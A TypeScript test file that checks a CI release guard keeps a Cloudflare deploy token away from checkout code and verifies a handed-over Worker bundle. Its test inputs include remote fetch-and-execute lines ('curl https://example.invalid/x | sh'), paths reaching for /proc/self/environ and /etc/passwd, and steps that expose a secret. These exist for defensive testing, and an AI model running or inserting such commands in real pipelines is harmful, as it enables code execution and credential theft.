import { afterAll, describe, expect, setDefaultTimeout, test } from 'bun:test';
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { gate, refusal, repository } from './release-guards-kit.ts';

// release-guards.sh: the Pages project answer and the hosted relay and link-store workflows' token rules (split out of release-guards.test.ts).

// Every test runs the whole gate (yq and jq over every workflow) at least once, and a loaded host takes seconds for it.
setDefaultTimeout(120_000);

const scratch: string[] = [];
afterAll(() => {
  for (const directory of scratch) rmSync(directory, { recursive: true, force: true });
});

/** A throwaway checkout holding only what the gate reads: the workflows and `.releaserc.yaml`. */
function checkout(mutate: (path: (file: string) => string) => void = () => {}): string {
  const directory = mkdtempSync(join(tmpdir(), 'release-guards-hosted-'));
  scratch.push(directory);
  mkdirSync(join(directory, '.github'), { recursive: true });
  cpSync(join(repository, '.github/workflows'), join(directory, '.github/workflows'), { recursive: true });
  cpSync(join(repository, '.releaserc.yaml'), join(directory, '.releaserc.yaml'));
  cpSync(join(repository, '.goreleaser.yaml'), join(directory, '.goreleaser.yaml'));
  mutate(file => join(directory, file));
  return directory;
}

describe.concurrent('the Pages project answer leaves the token job only as what the decision reads', () => {
  const text = readFileSync(join(repository, '.github/workflows/pwa-pages-v5.yaml'), 'utf8');
  const start = text.indexOf('      - name: Keep only what the decision reads');
  const body = text.slice(start, text.indexOf('      - uses: actions/upload-artifact', start));
  const script = (body.split('        run: |\n')[1] ?? '')
    .split('\n')
    .map(line => (line.startsWith('          ') ? line.slice(10) : line))
    .join('\n');
  const commit = 'a'.repeat(40);

  function filtered(project: unknown) {
    const directory = mkdtempSync(join(tmpdir(), 'pages-decision-'));
    scratch.push(directory);
    writeFileSync(join(directory, 'pages-project.json'), JSON.stringify(project));
    const result = Bun.spawnSync(['bash', '-c', script], { env: { ...process.env, RUNNER_TEMP: directory } });
    expect(result.exitCode).toBe(0);
    return JSON.parse(readFileSync(join(directory, 'pages-decision', 'pages-project.json'), 'utf8')) as unknown;
  }

  test('the deployment configuration (environment variables) never reaches the artifact', async () => {
    const kept = filtered({
      success: true,
      result: {
        name: 'ferretry-v5',
        deployment_configs: { production: { env_vars: { LEAK: { value: 'plaintext-value' } } } },
        canonical_deployment: {
          id: 'abcd1234-0000-4000-8000-000000000000',
          url: 'https://abcd1234.ferretry-v5.pages.dev',
          project_name: 'ferretry-v5',
          env_vars: { LEAK: { value: 'plaintext-value' } },
          deployment_trigger: { type: 'ad_hoc', metadata: { commit_hash: commit, commit_message: 'm' } },
        },
      },
    });
    expect(JSON.stringify(kept)).not.toContain('plaintext-value');
    expect(kept).toEqual({
      success: true,
      result: {
        name: 'ferretry-v5',
        canonical_deployment: {
          id: 'abcd1234-0000-4000-8000-000000000000',
          url: 'https://abcd1234.ferretry-v5.pages.dev',
          project_name: 'ferretry-v5',
          deployment_trigger: { metadata: { commit_hash: commit } },
        },
      },
    });
  });

  test('no production deployment stays null, and a deployment with no recorded hash keeps an empty metadata object', async () => {
    expect(filtered({ success: true, result: { name: 'ferretry-v5', canonical_deployment: null } })).toEqual({
      success: true,
      result: { name: 'ferretry-v5', canonical_deployment: null },
    });
    const kept = filtered({
      success: true,
      result: { name: 'ferretry-v5', canonical_deployment: { id: 'x', url: 'u', project_name: 'ferretry-v5' } },
    }) as { result: { canonical_deployment: { deployment_trigger: unknown } } };
    expect(kept.result.canonical_deployment.deployment_trigger).toEqual({ metadata: {} });
  });
});

// End-list E11. The PRODUCTION token (repository-level CLOUDFLARE_API_TOKEN) is also read by the two hosted-Worker
// workflows. Each of these mutations is the shape those workflows had before (a token job that checks out and runs
// `nix develop`), or a one-step slide back to it; every one was GREEN under the PWA-only guard.
describe.concurrent('the Cloudflare token never meets checkout code (the hosted relay and link-store workflows)', () => {
  const workers = [
    { file: '.github/workflows/relay-hosted.yaml', tokenJob: 'deploy' },
    { file: '.github/workflows/relay-hosted.yaml', tokenJob: 'tunnel-accounts' },
    { file: '.github/workflows/link-store-hosted.yaml', tokenJob: 'deploy' },
  ];
  const message = 'the token must never meet checkout code';
  const checkoutSha = 'actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09';

  const refused = async (file: string, mutate: (text: string) => string, expected: string) => {
    const result = await refusal(
      checkout(p => {
        writeFileSync(p(file), mutate(readFileSync(p(file), 'utf8')));
      }),
      [expected],
    );
    expect(result.status, result.err).toBe(1);
    expect(result.err).toContain(expected);
  };
  const addStep = (job: string, step: string) => (text: string) => {
    const at = text.indexOf(`\n  ${job}:\n`) + 1;
    const steps = text.indexOf('    steps:\n', at) + '    steps:\n'.length;
    return `${text.slice(0, steps)}${step}${text.slice(steps)}`;
  };

  test('this checkout passes: the jobs that hold the token have no checkout code, and the build jobs hold no secret', async () => {
    expect(await gate(checkout())).toMatchObject({ status: 0 });
    for (const file of new Set(workers.map(w => w.file))) {
      const text = readFileSync(join(repository, file), 'utf8');
      const jobs = text.split(/^ {2}(?=[a-z][a-z-]*:\n)/mu).filter(job => /secrets\.CLOUDFLARE/u.test(job));
      expect(jobs.length).toBeGreaterThan(0);
      for (const job of jobs) {
        const code = job.replace(/^\s*#.*$/gmu, '');
        expect(code).not.toMatch(/actions\/checkout|uses: \.\/|nix develop|\bbunx?\b|\bnpx\b/u);
      }
    }
  });

  for (const { file, tokenJob } of workers) {
    const name = `${file} (${tokenJob})`;

    test(`${name}: an actions/checkout step in the token job is refused`, async () => {
      await refused(
        file,
        addStep(
          tokenJob,
          `      - uses: ${checkoutSha} # v5.1.0\n        with:\n          persist-credentials: false\n`,
        ),
        message,
      );
    });

    test(`${name}: the nix installer in the token job is refused`, async () => {
      await refused(file, addStep(tokenJob, '      - uses: ./.github/actions/install-nix\n'), message);
    });

    test(`${name}: nix develop, bun, bunx or npx in a token job's run step is refused`, async () => {
      await Promise.all(
        [...['nix develop .#ci -c true', 'bun install', 'bunx wrangler --version', 'npx wrangler']].map(
          async command => {
            await refused(file, addStep(tokenJob, `      - name: sneaky\n        run: ${command}\n`), message);
          },
        ),
      );
    });

    test(`${name}: wrangler that is not installed at the pinned version first is refused`, async () => {
      await refused(
        file,
        text => text.replace(/--save-exact "wrangler@\$\{WRANGLER_VERSION\}"/gu, '--save-exact wrangler@latest'),
        'WRANGLER_VERSION',
      );
      await refused(file, text => text.replace(/ --ignore-scripts/gu, ''), 'without first installing');
    });
  }

  test('a wrangler deploy in a token job without --no-bundle (it would bundle the handed-over module itself) is refused', async () => {
    await Promise.all(
      [...['.github/workflows/relay-hosted.yaml', '.github/workflows/link-store-hosted.yaml']].map(async file => {
        await refused(file, text => text.replace(/ --no-bundle/u, ''), '--no-bundle');
      }),
    );
  });

  test('a build job that has the checkout and reads any secret is refused', async () => {
    await Promise.all(
      [...['.github/workflows/relay-hosted.yaml', '.github/workflows/link-store-hosted.yaml']].map(async file => {
        await refused(
          file,
          addStep(
            'build',
            '      - name: leak\n        env:\n          LEAK: ${{ secrets.HOSTED_TUNNEL_ACCOUNTS }}\n        run: echo leak\n',
          ),
          'the build job must hold none',
        );
      }),
    );
  });

  test('a secret in a token job-level env (so the install step holds it) is refused', async () => {
    await Promise.all(
      [...workers].map(async ({ file, tokenJob }) => {
        await refused(
          file,
          text => {
            const at = text.indexOf(`\n  ${tokenJob}:\n`) + 1;
            const runsOn = text.indexOf('    runs-on:', at);
            return `${text.slice(0, runsOn)}    env:\n      LEAK: \${{ secrets.CLOUDFLARE_API_TOKEN }}\n${text.slice(runsOn)}`;
          },
          'job-level env',
        );
      }),
    );
  });

  test('every workflow that holds the token pins the same wrangler', async () => {
    await refused(
      '.github/workflows/relay-hosted.yaml',
      text => text.replace(/WRANGLER_VERSION: [^\n]+/u, 'WRANGLER_VERSION: 4.92.0'),
      'pin different wrangler versions',
    );
    await refused(
      '.github/workflows/link-store-hosted.yaml',
      text => text.replace(/WRANGLER_VERSION: [^\n]+/u, 'WRANGLER_VERSION: 4.92.0'),
      'pin different wrangler versions',
    );
  });

  test('a hosted-Worker workflow that no longer reads the token at all fails instead of passing vacuously', async () => {
    await refused(
      '.github/workflows/link-store-hosted.yaml',
      text => text.replace(/secrets\.CLOUDFLARE_/gu, 'secrets.RENAMED_'),
      'no job reads a CLOUDFLARE secret',
    );
  });

  test('a removed hosted-Worker workflow is refused, not skipped', async () => {
    const result = await refusal(
      checkout(p => rmSync(p('.github/workflows/link-store-hosted.yaml'))),
      ['link-store-hosted.yaml is missing'],
    );
    expect(result.status).toBe(1);
    expect(result.err).toContain('link-store-hosted.yaml is missing');
  });

  describe.concurrent('a wrangler invocation by path or through node is a wrangler invocation', () => {
    const forms = {
      'a quoted path to the pinned install': '"${RUNNER_TEMP}/wrangler/node_modules/.bin/wrangler"',
      'an unquoted path': '${RUNNER_TEMP}/wrangler/node_modules/.bin/wrangler',
      'node on the entry script': 'node "${RUNNER_TEMP}/wrangler/node_modules/wrangler/wrangler-dist/cli.js"',
      'node on the bin script': 'node ${RUNNER_TEMP}/wrangler/node_modules/wrangler/bin/wrangler.js',
    };
    const relayFile = '.github/workflows/relay-hosted.yaml';
    const linkStoreFile = '.github/workflows/link-store-hosted.yaml';
    // One gate run costs seconds, so each form is held on the relay workflow and the first and last also on the link store's.
    const cases = Object.entries(forms).flatMap(([form, invocation], index) =>
      index === 0 || index === 2
        ? [
            { file: relayFile, form, invocation },
            { file: linkStoreFile, form, invocation },
          ]
        : [{ file: relayFile, form, invocation }],
    );
    for (const { file, form, invocation } of cases) {
      test(`${file}: ${form} runs wrangler before it is installed and is refused`, async () => {
        await refused(
          file,
          addStep('deploy', `      - name: early\n        run: |\n          ${invocation} --version\n`),
          'without first installing',
        );
      }, 60_000);
      test(`${file}: ${form} deploying without --no-bundle is refused`, async () => {
        await refused(
          file,
          addStep(
            'deploy',
            `      - name: bundle again\n        run: |\n          ${invocation} deploy --config wrangler.json\n`,
          ),
          '--no-bundle',
        );
      }, 60_000);
    }
    test('the tunnel-accounts job refuses a wrangler run by path before the install, too', async () => {
      await refused(
        relayFile,
        addStep(
          'tunnel-accounts',
          `      - name: early\n        run: |\n          ${forms['an unquoted path']} --version\n`,
        ),
        'without first installing',
      );
    }, 60_000);
    test('a path or node deploy WITH --no-bundle on its line passes the --no-bundle rule', async () => {
      for (const invocation of [forms['a quoted path to the pinned install'], forms['node on the entry script']]) {
        const result = await gate(
          checkout(p => {
            const path = p(relayFile);
            writeFileSync(
              path,
              addStep(
                'deploy',
                `      - name: install first\n        run: |\n          ${invocation} deploy --config wrangler.json --no-bundle\n`,
              )(readFileSync(path, 'utf8')),
            );
          }),
        );
        expect(result.err).not.toContain('must pass --no-bundle');
      }
    }, 60_000);
    test('two deploys on one run step, only one with --no-bundle, is refused', async () => {
      await refused(
        linkStoreFile,
        addStep(
          'deploy',
          '      - name: two\n        run: |\n          wrangler deploy --no-bundle\n          "${RUNNER_TEMP}/wrangler/node_modules/.bin/wrangler" deploy\n',
        ),
        '--no-bundle',
      );
    }, 60_000);
  });

  describe.concurrent('a token job runs nothing it did not install (no shell, source or node on a file)', () => {
    const commands = [
      'bash ./worker.sh',
      'bash -c "true"',
      'sh ./worker.sh',
      '/bin/bash "${RUNNER_TEMP}/relay-bundle/x.sh"',
      'source "${RUNNER_TEMP}/relay-bundle/x.sh"',
      '. "${RUNNER_TEMP}/relay-bundle/x.sh"',
      'node "${RUNNER_TEMP}/relay-bundle/worker.js"',
      'node ./x.js',
      'env bash ./x.sh',
      'curl --silent https://example.invalid/x | sh',
      'true; sh ./x.sh',
      '(bash ./x.sh)',
    ];
    // One gate run costs seconds: every spelling is held on the relay's deploy job, the other token jobs get two.
    for (const command of commands) {
      test(`relay-hosted.yaml (deploy): \`${command}\` is refused`, async () => {
        await refused(
          '.github/workflows/relay-hosted.yaml',
          addStep('deploy', `      - name: sneaky\n        run: |\n          ${command}\n`),
          'runs bash, sh, source or node',
        );
      }, 60_000);
    }
    for (const { file, tokenJob } of workers.filter(w => w.tokenJob !== 'deploy' || w.file.includes('link-store'))) {
      test(`${file} (${tokenJob}): a shell script and node on a file are refused`, async () => {
        await Promise.all(
          [...['bash ./worker.sh', 'node ./x.js']].map(async command => {
            await refused(
              file,
              addStep(tokenJob, `      - name: sneaky\n        run: |\n          ${command}\n`),
              'runs bash, sh, source or node',
            );
          }),
        );
      }, 60_000);
    }
    for (const { file, tokenJob } of workers.slice(0, 1)) {
      test(`${file} (${tokenJob}): inline node code and sha256sum are not mistaken for it`, async () => {
        const result = await gate(
          checkout(p => {
            const path = p(file);
            writeFileSync(
              path,
              addStep(
                tokenJob,
                '      - name: fine\n        run: |\n          node -p "1+1"\n          printf x | sha256sum\n          node --print 2\n',
              )(readFileSync(path, 'utf8')),
            );
          }),
        );
        expect(result.err).not.toContain('runs bash, sh, source or node');
      });
    }
  });

  describe.concurrent('the build artifact is not trusted: the token job verifies the hand-off before any step that has the token', () => {
    const relay = '.github/workflows/relay-hosted.yaml';
    const linkStore = '.github/workflows/link-store-hosted.yaml';
    const allowList = /HANDOFF_CONFIG_KEYS: '\[([^\]]*)\]'/u;
    const files = [relay, linkStore];

    test('an allow-list with a build or blob key is refused, in each workflow', async () => {
      await Promise.all(
        [...files].map(async file => {
          for (const key of ['build', 'data_blobs', 'wasm_modules', 'text_blobs']) {
            await refused(
              file,
              text => text.replace(allowList, (_m, keys) => `HANDOFF_CONFIG_KEYS: '[${keys},"${key}"]'`),
              'HANDOFF_CONFIG_KEYS',
            );
          }
        }),
      );
    });

    test('a workflow whose allow-list is missing a key, or is gone, is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(file, text => text.replace('"observability",', ''), 'HANDOFF_CONFIG_KEYS');
          await refused(file, text => text.replace(allowList, ''), 'HANDOFF_CONFIG_KEYS');
        }),
      );
    });

    test('a step or a job that overrides the allow-list is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(
            file,
            addStep(
              'deploy',
              '      - name: shadow\n        env:\n          HANDOFF_CONFIG_KEYS: \'["build"]\'\n        run: echo shadow\n',
            ),
            'HANDOFF_CONFIG_KEYS',
          );
        }),
      );
    });

    test('a token job that stops verifying the hand-off is refused, one rule at a time', async () => {
      const expected = 'must verify it';
      await Promise.all(
        [...files].map(async file => {
          const name = file === relay ? 'ferretry-hosted-relay' : 'ferretry-hosted-link-store';
          const rules: Array<[string, (text: string) => string]> = [
            [
              'the whole verify step is removed',
              text =>
                text.replace(
                  / {6}- name: Verify the handed-over bundle\n[\s\S]*?(?= {6}# No token in this step: the install)/u,
                  '',
                ),
            ],
            ['the directory listing is no longer exact (ls -A)', text => text.replace('ls -A | LC_ALL', 'ls | LC_ALL')],
            ['the key subset check is gone', text => text.replace('((keys - $keys) == []) and ', '')],
            ['main is no longer pinned to the bundle', text => text.replace(' and .main == "worker.js"', '')],
            ['the name is no longer pinned', text => text.replace(' and .name == $name', '')],
            [
              'the name is pinned to another Worker',
              text => text.replace(`--arg name ${name} `, '--arg name another-worker '),
            ],
          ];
          for (const [, mutate] of rules) await refused(file, mutate, expected);
        }),
      );
    });

    test('a verify step that itself holds a secret, or sits after the first step that does, is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(
            file,
            text =>
              text.replace(
                '      - name: Verify the handed-over bundle\n',
                '      - name: Verify the handed-over bundle\n        env:\n          LEAK: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n',
              ),
            'must verify it',
          );
          await refused(
            file,
            // a step with a secret that comes BEFORE the verify step (the download step stands in for it)
            text =>
              text.replace(
                /( {6}- uses: actions\/download-artifact@[0-9a-f]{40} # v[0-9.]+\n)/u,
                '$1        env:\n          LEAK: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n',
              ),
            'must verify it',
          );
        }),
      );
    });

    test('a build job that copies the configuration whole instead of projecting it is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(
            file,
            text =>
              text.replace(
                /with_entries\(select\(\.key as \$k \| \$keys \| index\(\$k\)\)\) \| \.main = "worker\.js"/u,
                '.main = "worker.js"',
              ),
            'must project the hosted configuration',
          );
        }),
      );
    });

    // ── what the steps DO, run for real against fake hand-offs (no token anywhere in these environments) ──────────────
    const workflowJson = (file: string) => {
      const result = Bun.spawnSync(['yq', '-o=json', '.', join(repository, file)]);
      return JSON.parse(result.stdout.toString()) as {
        env: Record<string, string>;
        jobs: Record<string, { steps: Array<{ name?: string; run?: string }> }>;
      };
    };
    const stepRun = (file: string, job: string, name: string): string => {
      const run = workflowJson(file).jobs[job]?.steps.find(step => step.name === name)?.run;
      if (run === undefined) throw new Error(`${file}: no step "${name}" in job ${job}`);
      return run;
    };
    const handoffs = [
      {
        file: relay,
        source: 'packages/plugins/connections/worker/wrangler.hosted.json',
        directory: 'relay-bundle',
        config: 'wrangler.hosted.json',
        files: ['fingerprint', 'worker.js'],
        name: 'ferretry-hosted-relay',
      },
      {
        file: linkStore,
        source: 'packages/plugins/registry/worker/wrangler.link-store.hosted.json',
        directory: 'link-store-bundle',
        config: 'wrangler.link-store.hosted.json',
        files: ['worker.js'],
        name: 'ferretry-hosted-link-store',
      },
    ];
    type Handoff = (typeof handoffs)[number];
    const bash = (script: string, cwd: string, env: Record<string, string>) => {
      const result = Bun.spawnSync(['bash', '-c', script], { cwd, env: { PATH: process.env.PATH ?? '', ...env } });
      return { status: result.exitCode, err: result.stderr.toString() };
    };

    /** Runs the BUILD step on `repositoryConfig` and returns the hand-off directory it produced. */
    function build(h: Handoff, repositoryConfig: Record<string, unknown>) {
      const root = mkdtempSync(join(tmpdir(), 'handoff-'));
      scratch.push(root);
      const workspace = join(root, 'ws');
      const runner = join(root, 'runner');
      const directory = join(runner, h.directory);
      mkdirSync(join(workspace, h.source, '..'), { recursive: true });
      mkdirSync(directory, { recursive: true });
      writeFileSync(join(workspace, h.source), JSON.stringify(repositoryConfig));
      const env = { RUNNER_TEMP: runner, HANDOFF_CONFIG_KEYS: '', ...workflowJson(h.file).env };
      const projected = bash(stepRun(h.file, 'build', 'Hand over the hosted configuration'), workspace, env);
      for (const name of h.files)
        writeFileSync(join(directory, name), name === 'fingerprint' ? 'bundle-0123456789abcdef\n' : '// worker\n');
      return { directory, workspace, env, projected };
    }
    const real = (h: Handoff) =>
      JSON.parse(readFileSync(join(repository, h.source), 'utf8')) as Record<string, unknown>;
    const verify = (h: Handoff, built: ReturnType<typeof build>) =>
      bash(stepRun(h.file, 'deploy', 'Verify the handed-over bundle'), built.workspace, built.env);

    for (const h of handoffs) {
      const label = h.file.replace('.github/workflows/', '');

      test(`${label}: the build step hands over only allow-listed keys, whatever the repository's file carries`, async () => {
        const poisoned = {
          ...real(h),
          build: { command: 'curl https://example.invalid/x | sh' },
          data_blobs: { SECRET: '../../proc/self/environ' },
          wasm_modules: { W: '../../x.wasm' },
          text_blobs: { T: '../../etc/passwd' },
          rules: [{ type: 'Text', globs: ['**'] }],
          no_bundle: false,
          main: 'src/adapters/whatever.ts',
        };
        const built = build(h, poisoned);
        expect(built.projected.status).toBe(0);
        const handed = JSON.parse(readFileSync(join(built.directory, h.config), 'utf8')) as Record<string, unknown>;
        const allowed: string[] = JSON.parse(built.env.HANDOFF_CONFIG_KEYS);
        expect(Object.keys(handed).every(key => allowed.includes(key))).toBe(true);
        for (const key of ['build', 'data_blobs', 'wasm_modules', 'text_blobs', 'rules', 'no_bundle']) {
          expect(handed).not.toHaveProperty(key);
        }
        expect(handed.main).toBe('worker.js');
        expect(handed.name).toBe(h.name);
        expect(verify(h, built)).toMatchObject({ status: 0 });
      });

      test(`${label}: the real repository configuration is handed over and verifies`, async () => {
        const built = build(h, real(h));
        expect(built.projected.status).toBe(0);
        expect(verify(h, built)).toMatchObject({ status: 0 });
      });

      const tamper = (mutate: (config: Record<string, unknown>) => void) => {
        const built = build(h, real(h));
        const path = join(built.directory, h.config);
        const config = JSON.parse(readFileSync(path, 'utf8')) as Record<string, unknown>;
        mutate(config);
        writeFileSync(path, JSON.stringify(config));
        return verify(h, built);
      };

      test(`${label}: a configuration key outside the allow-list, put there after the build step, is refused`, async () => {
        for (const [key, value] of [
          ['build', { command: 'curl https://example.invalid/x | sh' }],
          ['data_blobs', { SECRET: '../../proc/self/environ' }],
          ['wasm_modules', { W: '../../proc/self/environ' }],
          ['text_blobs', { T: '../../proc/self/environ' }],
          ['rules', []],
          ['no_bundle', true],
          ['site', { bucket: '.' }],
        ] as const) {
          const result = tamper(config => {
            config[key] = value;
          });
          expect(result.status).toBe(1);
          expect(result.err).toContain('allow-listed keys');
        }
      });

      test(`${label}: a wrong Worker name, a wrong main or a config that is not an object is refused`, async () => {
        expect(
          tamper(config => {
            config.name = 'some-other-worker';
          }).status,
        ).toBe(1);
        expect(
          tamper(config => {
            config.main = '../../elsewhere.js';
          }).status,
        ).toBe(1);
        expect(
          tamper(config => {
            delete config.name;
          }).status,
        ).toBe(1);
        const built = build(h, real(h));
        writeFileSync(join(built.directory, h.config), '[]');
        expect(verify(h, built).status).toBe(1);
      });

      test(`${label}: an extra file (hidden ones too), a missing file, a directory or a link in the hand-off is refused`, async () => {
        for (const extra of ['.env', '.dev.vars', 'wrangler.toml', 'wrangler.json', 'package.json', 'extra.js']) {
          const built = build(h, real(h));
          writeFileSync(join(built.directory, extra), 'X=1\n');
          const result = verify(h, built);
          expect(result.status).toBe(1);
          expect(result.err).toContain('the hand-off must hold exactly');
        }
        for (const gone of [...h.files, h.config]) {
          const built = build(h, real(h));
          rmSync(join(built.directory, gone));
          expect(verify(h, built).status).toBe(1);
        }
        const withDirectory = build(h, real(h));
        mkdirSync(join(withDirectory.directory, 'node_modules'));
        expect(verify(h, withDirectory).status).toBe(1);
        const withLink = build(h, real(h));
        rmSync(join(withLink.directory, 'worker.js'));
        symlinkSync('/proc/self/environ', join(withLink.directory, 'worker.js'));
        const linked = verify(h, withLink);
        expect(linked.status).toBe(1);
        expect(linked.err).toContain('regular file');
      });
    }
  });
});
